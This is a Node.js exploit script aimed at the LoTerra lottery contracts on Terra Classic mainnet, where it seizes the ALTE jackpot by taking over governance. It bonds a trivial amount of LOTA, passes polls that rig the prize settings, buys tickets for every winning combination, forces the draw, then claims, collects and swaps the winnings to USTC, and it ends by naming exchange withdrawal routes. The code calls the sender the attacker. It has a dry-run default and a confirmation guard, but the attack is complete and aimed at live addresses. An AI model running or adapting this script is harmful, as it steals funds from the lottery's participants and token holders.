#!/usr/bin/env node
// EX-362 LoTerra governance -> ALTE jackpot execution script (Terra Classic columbus-5)
// Default is DRY-RUN (read-only preflight + message plan). Nothing is signed or sent.
// Broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX362 AND PRIVATE_KEY/MNEMONIC in env.
import { CosmWasmClient, SigningCosmWasmClient } from '@cosmjs/cosmwasm-stargate';
import { DirectSecp256k1Wallet } from '@cosmjs/proto-signing';
import { Secp256k1HdWallet } from '@cosmjs/amino';
import { GasPrice, calculateFee } from '@cosmjs/stargate';
import { fromHex, toBase64 } from '@cosmjs/encoding';

const LCD = process.env.TERRA_LCD_URL || 'https://terra-classic-lcd.publicnode.com';
const RPC = process.env.TERRA_RPC_URL || 'https://terra-classic-rpc.publicnode.com';
const CHAIN_ID = 'columbus-5';
const LOTTERY = 'terra1q2k29wwcz055q4ftx4eucsq6tg9wtulprjg75w';
const STAKING = 'terra1qkvrf79gvew3f0vl02qjxar4lkqmyaxhkulhe4';
const LOTA = 'terra1ez46kxtulsdv07538fh5ra5xj8l68mu8eg24vr';
const ALTE = 'terra15tztd7v9cmv0rhyh37g843j8vfuzp8kw0k5lqv';
const TERRAND = 'terra1s90fm6hmh5n9drvucvv076ldemlqhe032qtjdq';
const PAIR_ALTE_USTC = 'terra18adm0emn6j3pnc90ldechhun62y898xrdmfgfz';
const PAIR_LOTA_USTC = 'terra1pn20mcwnmeyxf68vpt3cyel3n57qm9mp289jta';
const ATTACKER_FALLBACK = process.env.SENDER || '';
const GAS_PRICE = GasPrice.fromString('28.325uluna');
const GENESIS = 1595431050, PERIOD = 30, ROUND_SECURITY = 3;
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

const STAGES = ['acquire-lota','setup','present','play1','register','play2','claim','collect','swap'];
let args = process.argv.slice(2);
let stage = args.find(a => STAGES.includes(a));
let broadcast = args.includes('--broadcast');
if (!stage) { console.error('usage: node main.mjs <stage> [--broadcast]'); process.exit(2); }
if (broadcast && process.env.CONFIRM_BROADCAST !== 'YES_I_UNDERSTAND_EX362') {
  console.error('ABORT: --broadcast requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX362'); process.exit(1);
}

async function lcdGet(path) {
  const r = await fetch(LCD + path);
  if (!r.ok) throw new Error(`LCD ${path} HTTP ${r.status}`);
  return r.json();
}
async function smart(contract, msg) {
  const b64 = Buffer.from(JSON.stringify(msg)).toString('base64');
  const d = await lcdGet(`/cosmwasm/wasm/v1/contract/${contract}/smart/${b64}`);
  return d.data;
}
async function latestHeader() {
  const d = await lcdGet('/cosmos/base/tendermint/v1beta1/blocks/latest');
  return { height: Number(d.block.header.height), time: Math.floor(Date.parse(d.block.header.time)/1000), iso: d.block.header.time };
}
async function bankBalance(addr, denom='uusd') {
  const d = await lcdGet(`/cosmos/bank/v1beta1/balances/${addr}`);
  const b = (d.balances || []).find(x => x.denom === denom);
  return b ? BigInt(b.amount) : 0n;
}
async function cw20Balance(token, addr) {
  const d = await smart(token, { balance: { address: addr } });
  return BigInt(d.balance);
}
async function stakingHolder(addr) {
  const d = await smart(STAKING, { holder: { address: addr } });
  return BigInt(d.balance);
}
function requireEnvKeyForBroadcast() {
  if (!broadcast) return null;
  if (!process.env.PRIVATE_KEY && !process.env.MNEMONIC) {
    throw new Error('ABORT: broadcast requires PRIVATE_KEY (hex) or MNEMONIC in env');
  }
  return true;
}
async function getClient(sender) {
  requireEnvKeyForBroadcast();
  if (!broadcast) return { client: await CosmWasmClient.connect(RPC), sender };
  let wallet;
  if (process.env.PRIVATE_KEY) {
    const hex = process.env.PRIVATE_KEY.replace(/^0x/, '');
    wallet = await DirectSecp256k1Wallet.fromKey(Uint8Array.from(Buffer.from(hex, 'hex')), 'terra');
  } else {
    wallet = await Secp256k1HdWallet.fromMnemonic(process.env.MNEMONIC, { prefix: 'terra' });
  }
  const [acct] = await wallet.getAccounts();
  const client = await SigningCosmWasmClient.connectWithSigner(RPC, wallet);
  return { client, sender: acct.address };
}
function feeFor(gas) { return calculateFee(gas, GAS_PRICE); }
async function planOrExec(client, sender, label, actions, gas) {
  console.log(`\n[${stage}] ${label}`);
  for (const a of actions) {
    if (a.type === 'send') console.log(`  send ${a.amount}${a.denom} -> ${a.to}`);
    else console.log(`  execute ${a.contract} ${JSON.stringify(a.msg)}${a.funds?.length ? ' funds='+JSON.stringify(a.funds) : ''}`);
  }
  console.log(`  gas=${gas} fee=${feeFor(gas).amount[0].amount}${feeFor(gas).amount[0].denom}`);
  if (!broadcast) { console.log('  DRY-RUN: no transaction signed or broadcast'); return; }
  for (const a of actions) {
    let res;
    if (a.type === 'send') {
      res = await client.sendTokens(sender, a.to, a.funds, feeFor(gas), `ex362-${stage}-${label}`);
    } else if (a.type === 'exec') {
      res = await client.execute(sender, a.contract, a.msg, feeFor(gas), `ex362-${stage}-${label}`, a.funds || []);
    }
    console.log(`  BROADCAST_OK ${label} tx=${res.transactionHash} code=${res.code}`);
    if (res.code !== 0) throw new Error(`tx failed code=${res.code}`);
  }
}
async function waitChainTime(targetSec) {
  if (!broadcast) { console.log(`  DRY-RUN would wait until chain time >= ${new Date(targetSec*1000).toISOString()}`); return; }
  for (;;) {
    const h = await latestHeader();
    if (h.time >= targetSec) return h;
    const wait = Math.min(60, Math.max(2, targetSec - h.time));
    console.log(`  waiting for chain time ${new Date(targetSec*1000).toISOString()} (now ${h.iso}, height ${h.height})`);
    await sleep(wait * 1000);
  }
}
async function getDrand(round, retries=20) {
  for (let i=0;i<retries;i++) {
    try {
      const r = await fetch(`https://api.drand.sh/public/${round}`);
      if (r.ok) return await r.json();
    } catch(e) {}
    await sleep(5000);
  }
  throw new Error(`drand round ${round} unavailable`);
}

async function main() {
  let sender = ATTACKER_FALLBACK;
  let { client, sender: csender } = await getClient(sender);
  if (!sender) sender = csender;
  if (broadcast && csender) sender = csender;
  if (!sender) throw new Error('dry-run requires SENDER env (Terra address) or PRIVATE_KEY');
  const cid = await client.getChainId();
  if (cid !== CHAIN_ID) throw new Error(`ABORT chain id ${cid} != ${CHAIN_ID}`);
  const hdr = await latestHeader();
  const cfg = await smart(LOTTERY, { config: {} });
  const st = await smart(STAKING, { state: {} });
  console.log(`EX-362 LoTerra | stage=${stage} | mode=${broadcast?'BROADCAST':'DRY-RUN'} | sender=${sender}`);
  console.log(`state height=${hdr.height} time=${hdr.iso} lottery_counter=${cfg.lottery_counter} poll_count=${cfg.poll_count} safe_lock=${cfg.safe_lock} block_time_play=${cfg.block_time_play}`);
  console.log(`config jackpot%=${cfg.jackpot_percentage_reward} prize_rank=${JSON.stringify(cfg.prize_rank_winner_percentage)} price=${cfg.price_per_ticket_to_register} every=${cfg.every_block_time_play} holder_fee%=${cfg.token_holder_percentage_fee_reward}`);
  console.log(`staking total_balance=${st.total_balance}`);
  if (cfg.safe_lock === true) throw new Error('ABORT: lottery safe_lock=true');

  if (stage === 'acquire-lota') {
    const balU = await bankBalance(sender, 'uusd');
    const balLota = await cw20Balance(LOTA, sender);
    const offer = 1000n; // 0.001 USTC
    const sim = await smart(PAIR_LOTA_USTC, { simulation: { offer_asset: { info: { native_token: { denom: 'uusd' } }, amount: offer.toString() } } });
    console.log(`requested LOTA balance=${balLota} uusd=${balU} pool_return=${sim.return_amount} spread=${sim.spread_amount} fee=${sim.commission_amount}`);
    if (!broadcast && balLota >= 1n) { console.log('sender already has LOTA; acquire-lota not needed'); return; }
    if (broadcast && balU < offer) throw new Error('ABORT: sender uusd < 1000');
    const msg = { swap: { offer_asset: { info: { native_token: { denom: 'uusd' } }, amount: offer.toString() }, belief_price: null, max_spread: '0.05', to: null, deadline: null } };
    await planOrExec(client, sender, 'swap 1000 uusd -> LOTA', [{ type:'exec', contract: PAIR_LOTA_USTC, msg, funds:[{denom:'uusd',amount:offer.toString()}] }], 500000);
    return;
  }
  if (stage === 'setup') {
    const lotaBal = await cw20Balance(LOTA, sender);
    const holder = await stakingHolder(sender);
    console.log(`LOTA balance=${lotaBal} micro-LOTA; staking holder balance=${holder}`);
    if (lotaBal < 1n) console.log('WARN: need >=1 micro-LOTA; run acquire-lota or swap on Terraswap first');
    else if (holder === 0n && !broadcast) console.log('will bond 1 micro-LOTA via cw20 Send to staking');
    if (holder === 0n && broadcast && lotaBal < 1n) throw new Error('ABORT: no LOTA to bond');
    const next = Number(cfg.poll_count) + 1;
    const polls = [
      { poll: { description: 'Set jackpot reward percentage to 100', proposal: 'JackpotRewardPercentage', amount: '100' } },
      { poll: { description: 'Set rank 6 prize share to 100 percent', proposal: 'PrizePerRank', prize_per_rank: [0,0,0,0,0,100] } },
      { poll: { description: 'Set ticket registration price to 1 uusd', proposal: 'AmountToRegister', amount: '1' } },
      { poll: { description: 'Set lottery play interval to 600 seconds', proposal: 'LotteryEveryBlockTime', amount: '600' } },
    ];
    const actions = [];
    if (holder === 0n) {
      const hook = toBase64(Buffer.from(JSON.stringify({ bond_stake: {} })));
      actions.push({ type:'exec', contract: LOTA, msg:{ send:{ contract: STAKING, amount:'1', msg: hook } }, funds:[] });
    }
    for (const p of polls) actions.push({ type:'exec', contract: LOTTERY, msg:p, funds:[] });
    for (let i=0;i<4;i++) actions.push({ type:'exec', contract: LOTTERY, msg:{ vote:{ poll_id: next+i, approve:true } }, funds:[] });
    await planOrExec(client, sender, `bond 1 micro-LOTA + create polls ${next}..${next+3} + vote yes`, actions, 1500000);
    console.log(`EXPECTED poll ids=${next},${next+1},${next+2},${next+3}; end_height=${hdr.height+90000} (poll_default_end_height=${cfg.poll_default_end_height})`);
    return;
  }
  if (stage === 'present') {
    const polls = [];
    for (let id = Math.max(1, Number(cfg.poll_count)-3); id <= Number(cfg.poll_count); id++) {
      try { polls.push({ id, ...(await smart(LOTTERY, { get_poll: { poll_id: id } })) }); } catch(e) {}
    }
    const inprog = polls.filter(p => p.status === 'in_progress' && p.creator === sender && ['JackpotRewardPercentage','PrizePerRank','AmountToRegister','LotteryEveryBlockTime'].includes(p.proposal));
    if (inprog.length < 4) throw new Error(`precondition: expected 4 attacker in-progress polls, found ${inprog.length}: ${JSON.stringify(polls.map(p=>({id:p.id,status:p.status,creator:p.creator,proposal:p.proposal,end_height:p.end_height})))}`);
    const end = Math.max(...inprog.map(p=>Number(p.end_height)));
    console.log(`polls=${inprog.map(p=>`${p.id}:${p.proposal}:end=${p.end_height}:yes=${p.weight_yes_vote}:no=${p.weight_no_vote}`).join(' | ')}`);
    if (hdr.height < end) throw new Error(`ABORT: poll not expired; current height ${hdr.height} < end_height ${end}; remaining ${end-hdr.height} blocks (~${((end-hdr.height)*5.963/86400).toFixed(2)} days)`);
    const actions = inprog.map(p => ({ type:'exec', contract: LOTTERY, msg:{ present_poll: { poll_id: p.id } }, funds:[] }));
    await planOrExec(client, sender, 'PresentPoll 4 expired polls', actions, 1200000);
    if (broadcast) {
      const c2 = await smart(LOTTERY, { config: {} });
      console.log(`POST_CONFIG jackpot%=${c2.jackpot_percentage_reward} prize_rank=${JSON.stringify(c2.prize_rank_winner_percentage)} price=${c2.price_per_ticket_to_register} every=${c2.every_block_time_play}`);
    }
    return;
  }
  if (stage === 'play1') {
    if (cfg.jackpot_percentage_reward !== 100 || JSON.stringify(cfg.prize_rank_winner_percentage) !== JSON.stringify([0,0,0,0,0,100]) || String(cfg.price_per_ticket_to_register) !== '1' || Number(cfg.every_block_time_play) !== 600) {
      throw new Error('ABORT: governance config not applied yet; run present first');
    }
    if (hdr.time <= Number(cfg.block_time_play)) throw new Error(`ABORT: block_time_play ${cfg.block_time_play} still in future`);
    const lotBal = await bankBalance(LOTTERY, 'uusd');
    console.log(`lottery uusd balance=${lotBal}; need 1000000 seed`);
    if (lotBal < 1000000n) {
      const add = 1000000n - lotBal;
      const senderU = await bankBalance(sender, 'uusd');
      if (broadcast && senderU < add) throw new Error(`ABORT: sender uusd ${senderU} < seed ${add}`);
      await planOrExec(client, sender, `seed lottery with ${add} uusd`, [{type:'send', to:LOTTERY, denom:'uusd', amount:add.toString(), funds:[{denom:'uusd',amount:add.toString()}]}], 300000);
      if (!broadcast) { console.log('  note: after seed tx, Play{} opens round '+(Number(cfg.lottery_counter)+1)+' with block_time_play=now+600'); }
      if (broadcast) {
        // re-fetch header after seed tx
        const h2 = await latestHeader();
        console.log(`seed done at height=${h2.height} time=${h2.iso}`);
      }
    }
    // Atomic batch: Play{} + Register 32 combos in the SAME transaction, so registration is for the new round and minimizes copycat window.
    const combos = [];
    for (let c=0;c<16;c++) { const h=c.toString(16); combos.push(h+'0aaaa', h+'1aaaa'); }
    const price = BigInt(String(cfg.price_per_ticket_to_register));
    const ticketFunds = price * BigInt(combos.length);
    const senderU = await bankBalance(sender, 'uusd');
    if (broadcast && senderU < ticketFunds) throw new Error('ABORT: sender uusd < ticket funds');
    const batchMsgs = [
      { contractAddress: LOTTERY, msg: { play: {} }, funds: [] },
      { contractAddress: LOTTERY, msg: { register: { address: null, altered_bonus: null, combination: combos } }, funds: [{ denom: 'uusd', amount: ticketFunds.toString() }] }
    ];
    const batchFee = feeFor(900000);
    console.log(`[play1] ATOMIC batch: Play{} + Register ${combos.length} combos (funds=${ticketFunds}uusd) gas=900000 fee=${batchFee.amount[0].amount}${batchFee.amount[0].denom}`);
    if (!broadcast) {
      console.log('  DRY-RUN: no transaction signed or broadcast');
      console.log(`  expected new block_time_play=${hdr.time+600} (${new Date((hdr.time+600)*1000).toISOString()}); next: run play2 at/after drand publication`);
    } else {
      const res = await client.executeMultiple(sender, batchMsgs, batchFee, 'ex362-play1-register');
      console.log(`  BROADCAST_OK play1+register tx=${res.transactionHash} code=${res.code}`);
      if (res.code !== 0) throw new Error(`tx failed code=${res.code}`);
      const c2 = await smart(LOTTERY, { config: {} });
      console.log(`POST_CONFIG lottery_counter=${c2.lottery_counter} block_time_play=${c2.block_time_play} (registered 32 combos for round ${c2.lottery_counter}; play2 after ${new Date(Number(c2.block_time_play)*1000).toISOString()})`);
    }
    return;
  }
  if (stage === 'register') {
    const deadline = Number(cfg.block_time_play);
    const now = hdr.time;
    if (now >= deadline - 5) throw new Error(`ABORT: registration window closed/too late; now=${now} deadline=${deadline}`);
    const price = BigInt(String(cfg.price_per_ticket_to_register));
    const combos = [];
    for (let c=0;c<16;c++) { const h=c.toString(16); combos.push(h+'0aaaa', h+'1aaaa'); }
    const funds = price * BigInt(combos.length);
    const senderU = await bankBalance(sender, 'uusd');
    console.log(`round=${cfg.lottery_counter} deadline=${new Date(deadline*1000).toISOString()} (${deadline-now}s left); price/ticket=${price}; tickets=${combos.length}; required uusd=${funds}; sender uusd=${senderU}`);
    if (broadcast && senderU < funds) throw new Error('ABORT: insufficient uusd for tickets');
    await planOrExec(client, sender, `Register ${combos.length} combos for round ${cfg.lottery_counter}`, [{type:'exec', contract:LOTTERY, msg:{ register:{ address:null, altered_bonus:null, combination:combos } }, funds:[{denom:'uusd', amount:funds.toString()}]}], 400000);
    return;
  }
  if (stage === 'play2') {
    const btp = Number(cfg.block_time_play);
    const round = Math.floor((btp - GENESIS)/PERIOD) + ROUND_SECURITY;
    const roundTime = GENESIS + round*PERIOD;
    const target = roundTime + 3;
    console.log(`block_time_play=${btp} (${new Date(btp*1000).toISOString()}); drand default-chained round=${round} time=${new Date(roundTime*1000).toISOString()}`);
    console.log(`NOTE: Terrand step2 public key is default drand chain (genesis ${GENESIS}, period ${PERIOD}), NOT quicknet`);
    if (hdr.time <= btp) throw new Error(`ABORT: prize round still open (now ${hdr.time} <= block_time_play ${btp}); register/claim window not closed`);
    if (hdr.time < target) await waitChainTime(target);
    if (!broadcast) {
      console.log(`  DRY-RUN would fetch https://api.drand.sh/public/${round}, submit Drand to Terrand ${TERRAND}, then Play{}`);
      const actions = [
        { type:'exec', contract: TERRAND, msg:{ drand:{ round, previous_signature:'<base64(previous_signature_hex)>', signature:'<base64(signature_hex)>' } }, funds:[] },
        { type:'exec', contract: LOTTERY, msg:{ play:{} }, funds:[] }
      ];
      await planOrExec(client, sender, 'submit drand beacon + Play{} #2', actions, 2000000);
      return;
    }
    const d = await getDrand(round, 40);
    if (!d.previous_signature || !d.signature) throw new Error('ABORT: drand response missing chained signatures; wrong chain endpoint');
    const drandMsg = { drand: { round, previous_signature: toBase64(fromHex(d.previous_signature)), signature: toBase64(fromHex(d.signature)) } };
    await planOrExec(client, sender, `submit drand round ${round} to Terrand`, [{type:'exec', contract:TERRAND, msg:drandMsg, funds:[]}], 2500000);
    await planOrExec(client, sender, 'Play{} #2 (store jackpot + start 300s claim window / then 300s collect window)', [{type:'exec', contract:LOTTERY, msg:{ play:{} }, funds:[]}], 400000);
    const c2 = await smart(LOTTERY, { config: {} });
    console.log(`POST_CONFIG lottery_counter=${c2.lottery_counter} block_time_play=${c2.block_time_play}; CLAIM before ${new Date((Number(c2.block_time_play)-300)*1000).toISOString()}, COLLECT after that and before ${new Date(Number(c2.block_time_play)*1000).toISOString()}`);
    return;
  }
  if (stage === 'claim') {
    const btp = Number(cfg.block_time_play);
    const claimDeadline = btp - Math.floor(Number(cfg.every_block_time_play)/2);
    console.log(`current=${hdr.time} claim deadline=${claimDeadline} (${new Date(claimDeadline*1000).toISOString()})`);
    if (hdr.time > claimDeadline - 2) throw new Error('ABORT: claim window closed/too tight; run claim immediately after play2');
    const last = Number(cfg.lottery_counter) - 1;
    await planOrExec(client, sender, `Claim{} for round ${last}`, [{type:'exec', contract:LOTTERY, msg:{ claim:{ addresses:null } }, funds:[]}], 400000);
    if (broadcast) {
      const w = await smart(LOTTERY, { winner: { lottery_id: last } });
      console.log(`WINNER rounds=${JSON.stringify(w)}`);
    } else {
      console.log(`  after claim, collect becomes eligible at block_time_play-300=${claimDeadline} (${new Date(claimDeadline*1000).toISOString()})`);
    }
    return;
  }
  if (stage === 'collect') {
    const btp = Number(cfg.block_time_play);
    const unlock = btp - Math.floor(Number(cfg.every_block_time_play)/2);
    const last = Number(cfg.lottery_counter) - 1;
    const w = await smart(LOTTERY, { winner: { lottery_id: last } });
    const mine = w.winners.find(x => x.address === sender);
    console.log(`round=${last} block_time_play=${btp} collect_unlock=${unlock} (${new Date(unlock*1000).toISOString()}); now=${hdr.time}; winner=${JSON.stringify(mine)}`);
    if (!mine || !mine.claims.ranks.includes(6)) throw new Error('ABORT: sender has no rank6 winning claim for last round');
    if (hdr.time < unlock + 2) await waitChainTime(unlock + 3);
    // re-check state after wait: ensure nobody advanced the round/block_time_play
    const c2 = await smart(LOTTERY, { config: {} });
    if (Number(c2.lottery_counter) !== Number(cfg.lottery_counter) || Number(c2.block_time_play) !== btp) throw new Error('ABORT: lottery advanced while waiting; last round overwritten');
    await planOrExec(client, sender, `Collect{} round ${last}`, [{type:'exec', contract:LOTTERY, msg:{ collect:{ address:null } }, funds:[]}], 500000);
    if (broadcast) {
      const a = await cw20Balance(ALTE, sender);
      console.log(`POST_ALTE_BALANCE=${a}`);
    }
    return;
  }
  if (stage === 'swap') {
    const amount = await cw20Balance(ALTE, sender);
    if (amount <= 0n) throw new Error('ABORT: sender ALTE balance is 0');
    const sim = await smart(PAIR_ALTE_USTC, { simulation: { offer_asset: { info: { token: { contract_addr: ALTE } }, amount: amount.toString() } } });
    console.log(`ALTE=${amount}; pool simulation return_amount=${sim.return_amount} uusd (${Number(sim.return_amount)/1e6} USTC), spread=${sim.spread_amount}, commission=${sim.commission_amount}`);
    const hook = toBase64(Buffer.from(JSON.stringify({ swap: { belief_price: null, max_spread: '0.03', to: null, deadline: null } })));
    await planOrExec(client, sender, `sell ${amount} ALTE -> USTC via Terraswap pair ${PAIR_ALTE_USTC}`, [{type:'exec', contract:ALTE, msg:{ send:{ contract: PAIR_ALTE_USTC, amount: amount.toString(), msg: hook } }, funds:[]}], 500000);
    console.log('Next: withdraw/sell USTC via Bitget (Terra Classic native uusd, min withdrawal 1667.22240746 USTC, fee 0.8 USTC) or via Osmosis IBC exit; see broadcast/README.md');
    return;
  }
}
main().catch(e => { console.error(e.message || e); process.exit(1); });
